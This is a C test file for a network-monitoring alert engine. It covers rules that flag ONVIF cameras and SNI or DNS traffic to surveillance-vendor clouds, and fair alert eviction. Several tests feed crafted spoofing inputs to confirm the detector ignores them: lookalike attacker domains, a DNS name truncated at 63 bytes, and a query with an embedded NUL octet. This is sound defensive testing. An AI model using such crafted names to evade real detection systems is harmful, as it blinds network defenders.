 * tests/test_onvif_discovery.c. Here the state the parser would have
 * produced is seeded directly onto sloth_state_t, same as every other
 * rule's end-to-end test in this file. */

static onvif_device_t *add_onvif(sloth_state_t *s, const char *ip,
                                 const char *uuid, int is_camera) {
    onvif_device_t *e = &s->onvif_devices[s->onvif_count++];
    snprintf(e->ip,   sizeof(e->ip),   "%s", ip);
    snprintf(e->uuid, sizeof(e->uuid), "%s", uuid);
    snprintf(e->kind, sizeof(e->kind), "Hello");
    e->is_camera = is_camera;
    e->last_seen = time(NULL);
    return e;
}

static void test_cam_ws_discovery_fires_on_camera(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_onvif(&s, "192.168.1.50", "urn:uuid:4509a7c0-3b13-11e6-ac61-9e71128cae77", 1);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_CAM_WS_DISCOVERY);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[i].detail, "192.168.1.50") != NULL);
        ASSERT(strcmp(s.alerts[i].key,
               "cam-wsd:urn:uuid:4509a7c0-3b13-11e6-ac61-9e71128cae77") == 0);
        /* Exposure, not adversary behaviour — see alert_technique(). */
        ASSERT_EQ((int)s.alerts[i].technique[0], 0);
    }
}

static void test_cam_ws_discovery_quiet_on_non_camera(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_onvif(&s, "192.168.1.60", "urn:uuid:aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee", 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_CAM_WS_DISCOVERY), -1);
}

static void test_cam_ws_discovery_keys_by_ip_without_uuid(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_onvif(&s, "10.0.0.5", "", 1);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_CAM_WS_DISCOVERY);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strcmp(s.alerts[i].key, "cam-wsd:10.0.0.5") == 0);
}

static void test_cam_ws_discovery_fires_once_per_device(void) {
    /* Stable dedup key across polls: a camera still on the network is
     * one alert with a rising count, not one per poll. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_onvif(&s, "192.168.1.50", "urn:uuid:4509a7c0-3b13-11e6-ac61-9e71128cae77", 1);
    alerts_update(&s);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_CAM_WS_DISCOVERY);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, 2);
    int seen = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_CAM_WS_DISCOVERY) seen++;
    ASSERT_EQ(seen, 1);
}

static void test_cam_ws_discovery_two_cameras_two_alerts(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_onvif(&s, "192.168.1.50", "urn:uuid:4509a7c0-3b13-11e6-ac61-9e71128cae77", 1);
    add_onvif(&s, "192.168.1.51", "urn:uuid:aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee", 1);
    alerts_update(&s);
    int seen = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_CAM_WS_DISCOVERY) seen++;
    ASSERT_EQ(seen, 2);
}

/* ── SURV_CLOUD_SNI (#105 family B) ──────────────────────
 *
 * State-seeded through add_tls(), the same helper the weak-TLS rule's
 * tests use: the SNI already reaches sloth_state_t as a plain
 * hostname, so there is no frame to hand-build here and nothing to
 * capture. The watchlist's own string cases live in
 * tests/test_vendor_watchlist.c; these cover the rule's behaviour. */

static void test_surv_cloud_sni_fires_on_axon_upload_host(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "ab4-upload.evidence.com", "TLS 1.3");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[i].detail, "axon") != NULL);
    ASSERT(strstr(s.alerts[i].detail, "ab4-upload.evidence.com") != NULL);
    /* The disclaimer is part of the finding, not decoration: the rule
       cannot tell an uploading device from a browser tab, and the only
       place an operator learns that is the alert row. */
    ASSERT(strstr(s.alerts[i].detail, "not distinguishable") != NULL);
}

static void test_surv_cloud_sni_names_flock_separately(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.7", "203.0.113.20",
            "transparency.flocksafety.com", "TLS 1.3");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strstr(s.alerts[i].detail, "flock-safety") != NULL);
}

static void test_surv_cloud_sni_quiet_on_unrelated_host(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "news.example", "TLS 1.3");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI) < 0);
}

static void test_surv_cloud_sni_quiet_on_lookalike_host(void) {
    /* The label-boundary case, driven through the rule rather than the
       matcher: a domain that merely ends with the table string. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "notevidence.com", "TLS 1.3");
    add_tls(&s, "10.0.0.6", "203.0.113.9",
            "evidence.com.attacker.example", "TLS 1.3");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI) < 0);
}

static void test_surv_cloud_sni_quiet_without_sni(void) {
    /* A ClientHello with no SNI leaves host empty. Firing on that would
       mean reporting a vendor the rule never saw named.
       Honest limit: this does NOT isolate the rule's own
       `if (!e->host[0]) continue;` guard. Deleting that line leaves the
       suite green, because vendor_watchlist_match_domain() rejects an
       empty host twice over (its NULL/empty check, and `dn < en` on the
       length). The guard is a redundant early-out, not the thing under
       test here — what this pins is the composite behaviour. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "", "TLS 1.3");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI) < 0);
}

static int surv_count(const sloth_state_t *s) {
    int n = 0;
    for (int k = 0; k < s->alert_count; k++)
        if (s->alerts[k].type == ALERT_TYPE_SURV_CLOUD_SNI) n++;
    return n;
}

static void test_surv_cloud_sni_one_alert_per_local_host(void) {
    /* Key is vendor + LOCAL host, not the hostname, so a dock handed
       two per-session upload names is one incident with a rising count
       rather than two alerts. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "a1.evidence.com", "TLS 1.3");
    add_tls(&s, "10.0.0.5", "203.0.113.9", "a2.evidence.com", "TLS 1.3");
    alerts_update(&s);
    ASSERT_EQ(surv_count(&s), 1);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, 2);
}

static void test_surv_cloud_sni_separates_two_local_hosts(void) {
    /* The question this rule answers is "WHICH of my hosts is talking
       to a surveillance cloud", so two hosts reaching the SAME vendor
       endpoint must be two incidents. Keyed on the endpoint, as this
       shipped, they collapsed into one that named only the first —
       measured by review. Endpoint and vendor are held constant here
       so the local host is the only thing that varies. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "evidence.com", "TLS 1.3");
    add_tls(&s, "10.0.0.9", "203.0.113.9", "evidence.com", "TLS 1.3");
    alerts_update(&s);
    ASSERT_EQ(surv_count(&s), 2);
}

static void test_surv_cloud_sni_two_vendors_two_alerts(void) {
    /* Vendor varies, local host held constant — the complement of the
       case above. The test this replaces varied vendor AND endpoint
       together, so it could not distinguish vendor-keying from
       endpoint-keying and its name claimed the latter. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "evidence.com", "TLS 1.3");
    add_tls(&s, "10.0.0.5", "203.0.113.9", "flocksafety.com", "TLS 1.3");
    alerts_update(&s);
    ASSERT_EQ(surv_count(&s), 2);
}

/* ── #96: the engine's eviction policy is fair between rules ──
 *
 * Every instance of the recurring saturation bug — #105's remotely
 * chosen key component, #107's unbounded release_count, #96's own
 * 128-beacon churn — had the same shape: one rule's cardinality was
 * unbounded, it filled all MAX_ALERTS slots, and because eviction picked
 * the globally oldest entry, every OTHER rule's findings were discarded
 * the moment they fired. Each was fixed in its own rule, which is why
 * there kept being a next one; these pin the property in the engine. */

static int fair_count(const sloth_state_t *s, alert_type_t t) {
    int n = 0;
    for (int i = 0; i < s->alert_count; i++)
        if (s->alerts[i].type == t) n++;
    return n;
}

/* `keys` distinct PORT_SCAN keys. MAX_SCAN_ENTRIES caps one poll's worth
 * of scan rows, so this takes several polls — which is also how the
 * field case arrived. `extra` is re-asserted on every poll so a victim
 * rule can be kept live alongside the flood. */
static void fair_flood_scans(int keys, void (*extra)(sloth_state_t *)) {
    int made = 0;
    while (made < keys) {
        /* static: inlined into a caller that holds two states of its
         * own, three ~2.8 MB frames outgrew the 8 MB stack once alert_t
         * gained the location stamp (2026-10-27). */
        static sloth_state_t f; seed_state(&f);
        if (extra) extra(&f);
        for (int i = 0; i < MAX_SCAN_ENTRIES && made < keys; i++, made++) {
            char ip[32];
            snprintf(ip, sizeof(ip), "10.%d.%d.%d",
                     made / 65536, (made / 256) % 256, made % 256);
            add_scan(&f, ip, 50, 1);
        }
        alerts_update(&f);
    }
}

static void fair_add_one_threat(sloth_state_t *s) {
    add_conn(s, "192.0.2.66", 443);      /* demo IOC → THREAT_IP, CRIT */
}

static void test_engine_fairness_a_flood_does_not_starve_another_rule(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    fair_add_one_threat(&s);
    alerts_update(&s);
    int i0 = find_alert(&s, ALERT_TYPE_THREAT_IP);
    ASSERT(i0 >= 0);
    char id0[ALERT_INCIDENT_ID_LEN];
    snprintf(id0, sizeof(id0), "%s", s.alerts[i0].incident_id);
    ASSERT(id0[0] != '\0');

    /* 300 distinct scan keys against 128 slots: saturated several times
       over. The THREAT_IP key is deliberately NOT re-asserted during the
       flood, so it is the oldest entry in the engine throughout — which
       is precisely what globally-oldest eviction threw away first. */
    fair_flood_scans(300, NULL);

    /* Read the engine back WITHOUT re-asserting the threat: a re-fire
       would mint a new entry and make find_alert() succeed even if the
       original had been evicted, which is the trap this assertion has to
       avoid. The incident id is the identity check — same id means the
       same entry survived, not that an identical finding re-fired. */
    sloth_state_t out; seed_state(&out);
    alerts_update(&out);
    ASSERT_EQ(out.alert_count, MAX_ALERTS);          /* really did evict */
    ASSERT(fair_count(&out, ALERT_TYPE_PORT_SCAN) > 1);
    int i1 = find_alert(&out, ALERT_TYPE_THREAT_IP);
    ASSERT(i1 >= 0);
    ASSERT_EQ(fair_count(&out, ALERT_TYPE_THREAT_IP), 1);
    if (i1 >= 0) {
        ASSERT_STR(out.alerts[i1].incident_id, id0);
        ASSERT_EQ(out.alerts[i1].resolved, 0);       /* not evicted-and-closed */
    }
    alerts_clear();
}

static void test_engine_fairness_one_rule_may_still_use_every_slot(void) {
    /* Work-conserving, and why this is not a per-type cap: with ~75
       types and 128 slots an equal share would be one or two each, and
       since most types hold nothing most of the time, most of the engine
       would sit idle. A rule with nothing to compete against gets all of
       it. */
    alerts_clear();
    fair_flood_scans(300, NULL);
    sloth_state_t out; seed_state(&out);
    alerts_update(&out);
    ASSERT_EQ(out.alert_count, MAX_ALERTS);
    ASSERT_EQ(fair_count(&out, ALERT_TYPE_PORT_SCAN), MAX_ALERTS);
    alerts_clear();
}

static void test_engine_fairness_the_flood_yields_slots_as_others_fire(void) {
    /* The flood goes FIRST here, so the quiet rule is not an incumbent
       being protected — it arrives at a full engine and still gets in,
       twice, and the slots come out of the largest holder. */
    alerts_clear();
    fair_flood_scans(300, NULL);

    sloth_state_t s; seed_state(&s);
    add_conn(&s, "192.0.2.66", 443);
    add_conn(&s, "192.0.2.99", 8443);    /* a second demo IOC → 2nd key */
    alerts_update(&s);

    ASSERT_EQ(s.alert_count, MAX_ALERTS);
    ASSERT_EQ(fair_count(&s, ALERT_TYPE_THREAT_IP), 2);
    ASSERT_EQ(fair_count(&s, ALERT_TYPE_PORT_SCAN), MAX_ALERTS - 2);
    alerts_clear();
}

static void test_surv_cloud_sni_endpoint_churn_does_not_fill_the_engine(void) {
    /* The regression that justified re-keying. The endpoint address is
       chosen by the REMOTE side and nothing bounds how many it uses, so
       keying on it let ordinary CDN rotation fan one benign host out
       across the whole alert engine: review measured 200 rows from one
       host to one vendor domain producing 127 incidents, s.alert_count
       at MAX_ALERTS, and real findings evicted. No attacker needed.
       Keyed on the local host it is one incident with a count of 200. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 200 && s.tls_log_count < MAX_TLS_LOG; i++) {
        char dst[32];
        snprintf(dst, sizeof(dst), "198.18.%d.%d", i / 256, i % 256);
        add_tls(&s, "10.0.0.5", dst, "evidence.com", "TLS 1.3");
    }
    const int rows = s.tls_log_count;
    ASSERT(rows > 1);
    alerts_update(&s);
    ASSERT_EQ(surv_count(&s), 1);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, rows);
    /* And the engine is nowhere near full, which is the property that
       actually matters to every other rule sharing it. */
    ASSERT(s.alert_count < 16);
}

static void test_surv_cloud_sni_keys_on_vendor_and_local_host(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "203.0.113.9", "evidence.com", "TLS 1.3");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT_STR(s.alerts[i].key, "surv-sni:axon:10.0.0.5");
    /* match_ip is the ENDPOINT while the key names the local host, so
       the two fields carry opposite ends of the conversation. Asserted
       because review found both undetected by mutation: swapping
       match_ip to e->src and the port to 0 left the suite green, and
       the per-alert pcap plumbing the commit body advertises depends on
       exactly these two values. */
    ASSERT_STR(s.alerts[i].match_ip, "203.0.113.9");
    ASSERT_EQ((int)s.alerts[i].match_port, 443);
    /* The local host must survive in the detail in FULL — with match_ip
       set to the remote end, the detail is the only field that carries
       it. An IPv6 literal is the case that caught the old %.20s. */
    ASSERT(strstr(s.alerts[i].detail, "10.0.0.5") != NULL);
    /* And the product family is printed, not just the vendor: review
       dropped `family` from the format and the argument list and the
       suite stayed green.

       Asserted in FULL ("evidence-cloud"), because a substring is not
       enough here: the first attempt looked for "evidence" and passed
       on the SNI host `evidence.com` with the family argument replaced
       by "". The mutation caught my own assertion, not the code. */
    ASSERT(strstr(s.alerts[i].detail, "axon") != NULL);
    ASSERT(strstr(s.alerts[i].detail, "evidence-cloud") != NULL);
}

static void test_surv_cloud_sni_names_the_product_family(void) {
    /* Flock's family string ("alpr-cloud") shares no substring with its
       domain, so this assertion cannot be satisfied by the hostname
       leaking through — the failure mode the axon case above had to be
       rescued from. A rule that names a vendor without naming what the
       traffic IS tells an operator half a finding. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.7", "203.0.113.20", "flocksafety.com", "TLS 1.3");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT(strstr(s.alerts[i].detail, "flock-safety") != NULL);
    ASSERT(strstr(s.alerts[i].detail, "alpr-cloud")   != NULL);
}

static void test_surv_cloud_sni_ipv6_local_host_is_not_truncated(void) {
    /* %.20s cut an IPv6 literal mid-address, and because the local host
       appears in no other field it was simply lost. Measured by review
       as "2001:db8:85a3:8d3:13 -> ...". */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    const char *v6 = "2001:db8:85a3:8d3:1319:8a2e:370:7348";
    add_tls(&s, v6, "2001:db8::9", "evidence.com", "TLS 1.3");
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT(strstr(s.alerts[i].detail, v6) != NULL);
}

static void test_surv_cloud_sni_has_no_attack_technique(void) {
    /* The exemption is the finding's shape, not an oversight: see
       research/papers/surveillance-vendor-endpoints.md. Pinned here
       too, because a later pass tempted to assign T1041 would
       otherwise only trip the corpus test's coverage branch. */
    const char *t = alert_technique(ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(t != NULL);
    ASSERT_EQ((int)strlen(t), 0);
}

/* ── SURV_DNS (#105 family B close-out) ──────────────────
 *
 * State-seeded dns_log rows, the shape dns_log_parse() leaves behind;
 * the parser's own RFC 1035 byte-array tests live in
 * tests/test_dns_log.c. The wall clock is pinned through the #88 seam
 * so the rows' timestamps and the engine's `now` agree exactly. */

static time_t g_surv_wall;
static time_t surv_wall(void) { return g_surv_wall; }

static void surv_dns_begin(sloth_state_t *s) {
    alerts_clear();
    g_surv_wall = (time_t)1700000000;
    sloth_clock_test_set(NULL, surv_wall);
    seed_state(s);
}

static void surv_dns_end(void) {
    sloth_clock_test_set(NULL, NULL);
}

static void add_surv_dns(sloth_state_t *s, const char *src,
                         const char *qname, int is_resp) {
    if (s->dns_log_count >= MAX_DNS_LOG) return;
    dns_log_entry_t *e = &s->dns_log[s->dns_log_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src,   sizeof(e->src),   "%s", src);
    snprintf(e->qname, sizeof(e->qname), "%s", qname);
    snprintf(e->qtype, sizeof(e->qtype), "A");
    if (is_resp) snprintf(e->answer, sizeof(e->answer), "203.0.113.30");
    e->is_resp = is_resp;
    e->ts      = g_surv_wall;
}

static int surv_dns_count(const sloth_state_t *s) {
    int n = 0;
    for (int k = 0; k < s->alert_count; k++)
        if (s->alerts[k].type == ALERT_TYPE_SURV_DNS) n++;
    return n;
}

static void test_surv_dns_fires_on_verkada_query(void) {
    sloth_state_t s; surv_dns_begin(&s);
    /* A hostname from Verkada's own US-region allowlist table. */
    add_surv_dns(&s, "10.0.0.5", "relay.prod-us-ohio.control.verkada.com", 0);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_DNS);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_LOW);
        ASSERT_STR(s.alerts[i].key, "surv-dns:verkada:10.0.0.5");
        /* match_ip is the asking host on 53: there is no vendor
           endpoint in a query, and the pcap worth having is that
           host's DNS. */
        ASSERT_STR(s.alerts[i].match_ip, "10.0.0.5");
        ASSERT_EQ((int)s.alerts[i].match_port, 53);
        ASSERT(strstr(s.alerts[i].detail, "10.0.0.5") != NULL);
        ASSERT(strstr(s.alerts[i].detail,
                      "relay.prod-us-ohio.control.verkada.com") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "verkada") != NULL);
        /* In full, and a family string that shares no substring with
           the qname, so the hostname cannot satisfy it. */
        ASSERT(strstr(s.alerts[i].detail, "camera-cloud") != NULL);
        ASSERT(strstr(s.alerts[i].detail, "not distinguishable") != NULL);
    }
    surv_dns_end();
}

static void test_surv_dns_quiet_on_response(void) {
    /* A response's src is the resolver. Keying on it would fold every
       client behind the resolver into one alert naming the resolver,
       so responses are skipped. Seen red by deleting `e->is_resp ||`
       from the rule's guard. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.1", "api.control.verkada.com", 1);
    add_surv_dns(&s, "10.0.0.1", "evidence.com", 1);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 0);
    surv_dns_end();
}

static void test_surv_dns_quiet_on_lookalike_and_unrelated(void) {
    /* The label-boundary cases driven through the rule. Seen red by
       replacing the boundary check in domain_suffix_match() with
       `return 1;`, which makes the first two rows fire. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.5", "notevidence.com", 0);
    add_surv_dns(&s, "10.0.0.5", "xcontrol.verkada.com", 0);
    add_surv_dns(&s, "10.0.0.5", "evidence.com.attacker.example", 0);
    add_surv_dns(&s, "10.0.0.5", "www.verkada.com", 0);
    add_surv_dns(&s, "10.0.0.5", "news.example", 0);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 0);
    surv_dns_end();
}

static void test_surv_dns_one_alert_per_local_host(void) {
    /* Vendor + local host, not qname: one camera resolving several
       allowlisted names is one incident with a rising count. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.5", "api.control.verkada.com", 0);
    add_surv_dns(&s, "10.0.0.5", "firmware.control.verkada.com", 0);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 1);
    int i = find_alert(&s, ALERT_TYPE_SURV_DNS);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, 2);
    surv_dns_end();
}

static void test_surv_dns_separates_two_local_hosts(void) {
    /* Vendor and qname held constant; only the asking host varies. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.5", "evidence.com", 0);
    add_surv_dns(&s, "10.0.0.6", "evidence.com", 0);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 2);
    surv_dns_end();
}

static void test_surv_dns_separates_two_vendors(void) {
    /* Host held constant; only the vendor varies. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.5", "evidence.com", 0);
    add_surv_dns(&s, "10.0.0.5", "flocksafety.com", 0);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 2);
    surv_dns_end();
}

static void test_surv_dns_qname_churn_does_not_fill_the_engine(void) {
    /* The qname is remote-influenced (a vendor's per-session names, or
       anything a page makes a browser resolve) and nothing bounds how
       many there are. Keyed on it, this would be the 127-incident
       engine fill SURV_CLOUD_SNI's review measured. */
    sloth_state_t s; surv_dns_begin(&s);
    char q[DNS_NAME_LEN];
    for (int n = 0; n < 200; n++) {
        snprintf(q, sizeof(q), "s%d.vstream.vnetcap.control.verkada.com", n);
        add_surv_dns(&s, "10.0.0.5", q, 0);
    }
    const int rows = s.dns_log_count;
    ASSERT(rows > 1);
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 1);
    int i = find_alert(&s, ALERT_TYPE_SURV_DNS);
    ASSERT(i >= 0);
    if (i >= 0) ASSERT_EQ(s.alerts[i].count, rows);
    ASSERT(s.alert_count < 16);
    surv_dns_end();
}

static void test_surv_dns_and_sni_are_separate_findings(void) {
    /* Corroboration, not merger: a lookup followed by the session is
       two findings at two tiers for one host and vendor, so a reader
       sees both pieces of evidence rather than one that hides which
       signal it came from. */
    sloth_state_t s; surv_dns_begin(&s);
    add_surv_dns(&s, "10.0.0.5", "api.control.verkada.com", 0);
    add_tls(&s, "10.0.0.5", "203.0.113.30", "api.control.verkada.com",
            "TLS 1.3");
    s.tls_log[s.tls_log_count - 1].ts = g_surv_wall;
    alerts_update(&s);
    int d = find_alert(&s, ALERT_TYPE_SURV_DNS);
    int t = find_alert(&s, ALERT_TYPE_SURV_CLOUD_SNI);
    ASSERT(d >= 0);
    ASSERT(t >= 0);
    if (d >= 0) ASSERT_EQ((int)s.alerts[d].sev, (int)ALERT_SEV_LOW);
    if (t >= 0) ASSERT_EQ((int)s.alerts[t].sev, (int)ALERT_SEV_WARN);
    surv_dns_end();
}

static void test_surv_dns_ipv6_local_host_is_not_truncated(void) {
    sloth_state_t s; surv_dns_begin(&s);
    const char *v6 = "2001:db8:85a3:8d3:1319:8a2e:370:7348";
    add_surv_dns(&s, v6, "evidence.com", 0);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_DNS);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, v6) != NULL);
        ASSERT_STR(s.alerts[i].match_ip, v6);
    }
    surv_dns_end();
}

static void test_surv_dns_longest_qname_survives_in_detail(void) {
    /* A 63-byte qname (the dns_log ceiling) next to a 45-byte IPv6
       source and the longest vendor/family must still fit the detail
       whole, or the finding loses the name it is about. qname_trunc
       is 0: this is a wire name of exactly 63 bytes, which the parser
       tells apart from a longer one cut to 63 (see
       test_surv_dns_quiet_on_truncated_qname and the wire-built pair
       below). */
    sloth_state_t s; surv_dns_begin(&s);
    const char *v6 = "2001:db8:85a3:8d3:1319:8a2e:370:7348";
    char q[DNS_NAME_LEN];
    const char *suffix = ".control.verkada.com";
    size_t pad = (size_t)(DNS_NAME_LEN - 1) - strlen(suffix);
    memset(q, 'a', pad);
    memcpy(q + pad, suffix, strlen(suffix) + 1);
    ASSERT_EQ((int)strlen(q), DNS_NAME_LEN - 1);
    add_surv_dns(&s, v6, q, 0);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_SURV_DNS);
    ASSERT(i >= 0);
    if (i >= 0) {
        ASSERT(strstr(s.alerts[i].detail, q) != NULL);
        ASSERT(strstr(s.alerts[i].detail, "not distinguishable") != NULL);
    }
    surv_dns_end();
}

static void test_surv_dns_quiet_on_truncated_qname(void) {
    /* The same 63 stored bytes, marked as a prefix of a longer wire
       name: what "<43 x a>.control.verkada.com.evil.example" leaves in
       qname. Matching it would report a Verkada lookup nobody made.
       Seen red by dropping `|| e->qname_trunc` from the rule's guard. */
    sloth_state_t s; surv_dns_begin(&s);
    char q[DNS_NAME_LEN];
    const char *suffix = ".control.verkada.com";
    size_t pad = (size_t)(DNS_NAME_LEN - 1) - strlen(suffix);
    memset(q, 'a', pad);
    memcpy(q + pad, suffix, strlen(suffix) + 1);
    add_surv_dns(&s, "10.0.0.5", q, 0);
    s.dns_log[s.dns_log_count - 1].qname_trunc = 1;
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 0);
    surv_dns_end();
}

/* Wire-built query (RFC 1035 §4.1.1 header, §3.1 labels) through
 * dns_log_parse() into the rule, so the parser's flag and the rule's
 * guard are exercised together. */
static int surv_wire_query(uint8_t *m, int msz, const char *const *labs,
                           int nlabs) {
    static const uint8_t hdr[12] = { 0x12,0x34, 0x01,0x00, 0x00,0x01,
                                     0x00,0x00, 0x00,0x00, 0x00,0x00 };
    int o = 0;
    if (msz < 12) return 0;
    memcpy(m, hdr, 12); o = 12;
    for (int i = 0; i < nlabs; i++) {
        int n = (int)strlen(labs[i]);
        if (o + 1 + n + 5 > msz) return 0;
        m[o++] = (uint8_t)n;
        memcpy(m + o, labs[i], (size_t)n); o += n;
    }
    m[o++] = 0x00;
    m[o++] = 0x00; m[o++] = 0x01;          /* QTYPE A  */
    m[o++] = 0x00; m[o++] = 0x01;          /* QCLASS IN */
    return o;
}

static void test_surv_dns_wire_name_cut_at_63_does_not_fire(void) {
    sloth_state_t s; surv_dns_begin(&s);
    char a[44]; memset(a, 'a', 43); a[43] = '\0';
    const char *labs[] = { a, "control", "verkada", "com", "evil", "example" };
    uint8_t m[128];
    int len = surv_wire_query(m, (int)sizeof m, labs, 6);
    ASSERT(len > 0);
    dns_log_entry_t e;
    ASSERT_EQ(dns_log_parse(m, len, "10.0.0.5", &e), 1);
    ASSERT_EQ((int)strlen(e.qname), DNS_NAME_LEN - 1);
    ASSERT_EQ((int)e.qname_trunc, 1);
    s.dns_log[s.dns_log_count++] = e;
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 0);
    surv_dns_end();
}

static void test_surv_dns_wire_name_of_exactly_63_fires(void) {
    /* The positive control for the test above: same labels minus the
       attacker's two, so the stored 63 bytes ARE the name. */
    sloth_state_t s; surv_dns_begin(&s);
    char a[44]; memset(a, 'a', 43); a[43] = '\0';
    const char *labs[] = { a, "control", "verkada", "com" };
    uint8_t m[128];
    int len = surv_wire_query(m, (int)sizeof m, labs, 4);
    ASSERT(len > 0);
    dns_log_entry_t e;
    ASSERT_EQ(dns_log_parse(m, len, "10.0.0.5", &e), 1);
    ASSERT_EQ((int)e.qname_trunc, 0);
    s.dns_log[s.dns_log_count++] = e;
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 1);
    surv_dns_end();
}

static void test_surv_dns_wire_name_with_nul_octet_does_not_fire(void) {
    /* "com\0x": the stored qname stops at the NUL and reads as
       api.control.verkada.com, a name that was never asked for. */
    sloth_state_t s; surv_dns_begin(&s);
    uint8_t m[64];
    static const uint8_t q[] = {
        0x12,0x34, 0x01,0x00, 0x00,0x01, 0x00,0x00, 0x00,0x00, 0x00,0x00,
        3,'a','p','i', 7,'c','o','n','t','r','o','l',
        7,'v','e','r','k','a','d','a', 5,'c','o','m',0x00,'x', 0,
        0x00,0x01, 0x00,0x01
    };
    memcpy(m, q, sizeof q);
    dns_log_entry_t e;
    ASSERT_EQ(dns_log_parse(m, (int)sizeof q, "10.0.0.5", &e), 1);
    ASSERT_STR(e.qname, "api.control.verkada.com");
    ASSERT_EQ((int)e.qname_trunc, 1);
    s.dns_log[s.dns_log_count++] = e;
    alerts_update(&s);
    ASSERT_EQ(surv_dns_count(&s), 0);
    surv_dns_end();
}

/* #152: THREAT_DOMAIN over the same wire-built names. The IOC match is
 * a suffix match, so the stored 63-byte prefix of
 * "<43 x a>.malware.testing.com.evil.example" reads as an IOC host
 * while the name actually queried is under evil.example. */
static int threat_domain_count(const sloth_state_t *s) {
    int n = 0;
    for (int i = 0; i < s->alert_count; i++)
        if (s->alerts[i].type == ALERT_TYPE_THREAT_DOMAIN) n++;
    return n;
}

